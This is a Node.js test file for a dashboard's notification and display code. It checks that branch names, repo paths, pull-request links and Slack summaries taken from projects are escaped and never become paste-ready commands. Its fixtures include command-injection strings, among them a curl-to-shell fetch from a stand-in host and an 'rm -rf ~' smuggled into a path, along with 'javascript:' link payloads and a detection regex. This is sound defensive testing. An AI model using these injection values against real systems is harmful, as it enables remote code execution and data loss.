// Text that comes from a project or an agent (a branch, a relay's id, a folder, a link) never becomes a command to
// paste, a script, or a ping: it is shown, and only plain names are put into a command (D-361).
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { serveDashboard } from "../src/dashboard.js";
import { appView } from "../src/app-view.js";
import { sendNotification } from "../src/notify.js";

const tmp = (p) => mkdtempSync(join(tmpdir(), p));
const gw = () => ({ env: { HOME: tmp("tp-home-"), CLI_BATON_CONFIG_DIR: tmp("tp-cfg-") }, stateDir: null, sharedDir: tmp("tp-shared-"), status: () => ({ targets: [] }), sessionStore: { list: () => [] }, redact: (s) => s, config: { targets: {} }, detected: [] });
const token = "text-from-projects-token-0123456789";

/** The full dashboard's own script, run on a report with just enough of a browser around it: what each part shows. */
async function page(finished) {
  const s = await serveDashboard({ gateway: gw(), token, port: 0, cwds: () => [] });
  let html, report;
  try {
    html = await (await fetch(s.url + "/")).text();
    report = { ...(await (await fetch(s.url + "/dashboard.json", { headers: { authorization: `Bearer ${token}` } })).json()), finished };
  } finally { await s.close(); }
  const script = html.split("<script>")[1].split("</script>")[0];
  const els = {};
  const sandbox = {
    document: { getElementById: (id) => (els[id] ??= { innerHTML: "", textContent: "", hidden: false }), querySelectorAll: () => [] },
    location: { hash: `#token=${token}`, pathname: "/" }, localStorage: { getItem: () => null, setItem() {} }, history: { replaceState() {} },
    URLSearchParams, Date, Math, Number, String, Object, setInterval: () => 0, navigator: { userAgent: "" },
    fetch: async () => ({ status: 200, json: async () => report })
  };
  const run = new Function(...Object.keys(sandbox), `return (async () => { ${script.replace("load().catch", "await load().catch")} })();`);
  await run(...Object.values(sandbox));
  return Object.values(els).map((e) => e.innerHTML).join("\n");
}

const done = (r) => ({ ref: "r1", path: "/work/shop", repo: "/work/shop", project: "shop", goal: "Add the cart", status: "done", phase: "finished", merged: false, branch: "baton/relay-r1", merge: { into: "main", clean: true, conflicts: [] }, turns: 2, endedAt: Date.now(), startedAt: Date.now() - 60000, agents: [], verification: { ok: true, full: true, problems: [], checks: [] }, ...r });
const copies = (html) => [...html.matchAll(/data-copy="([^"]*)"/g)].map((m) => m[1]);

test("the full dashboard offers a command to paste only when every name in it is plain", async () => {
  const plain = await page([done({})]);
  assert.ok(copies(plain).some((c) => c.includes("merge baton/relay-r1")), "plain names: the commands are there (so the test looks at the right card)");
  const hostile = [
    done({ branch: "x;curl${IFS}-s${IFS}example.invalid|sh" }),
    done({ ref: "r2", merge: { into: "main$(id)", clean: true, conflicts: [] } }),
    done({ ref: "r3", repo: "/work/shop\"; rm -rf ~; echo \"" }),
    done({ ref: "r4;touch${IFS}x", status: "stuck", merged: null, summary: "stuck" })
  ];
  const html = await page(hostile);
  for (const c of copies(html)) assert.ok(!/curl|\$\(id\)|rm -rf|touch/.test(c), `a command built from a project's text: ${c}`);
});

test("a pull request's link is followed only when it is a web address", async () => {
  const html = await page([done({ pr: "javascript:fetch('/settings',{method:'POST'})" })]);
  assert.ok(!/href="javascript:/i.test(html), "no script behind the link");
  const ok = await page([done({ pr: "https://github.com/o/r/pull/7" })]);
  assert.match(ok, /href="https:\/\/github\.com\/o\/r\/pull\/7"/);
  const v = appView({ at: Date.now(), relays: [], agents: [], finished: [done({ pr: "javascript:alert(1)", merged: true })] }, { now: Date.now() });
  assert.ok(v.finished.length && !v.finished.some((f) => String(f.pr ?? "").startsWith("javascript:")), "the app's page gets no such link either");
});

test("a Slack message can't ping the channel or hide a link: what a task says is escaped", async () => {
  const sent = [];
  const fetch = async (url, o) => { sent.push(JSON.parse(o.body)); return { ok: true, status: 200, text: async () => "ok" }; };
  const slack = ["https://hooks.slack.com/services", "T000", "B000", "part"].join("/");
  await sendNotification({ project: "shop", status: "done", summary: "Done <!channel> see <https://example.invalid|the report> & more" }, { env: {}, saved: { slack }, fetch, retryMs: 0 });
  const text = sent.map((b) => b.text).join("\n");
  assert.ok(text, "a message was sent");
  assert.ok(!text.includes("<!channel>") && !text.includes("<https://example.invalid|"), `Slack would act on: ${text}`);
  assert.match(text, /&lt;!channel&gt;/);
});
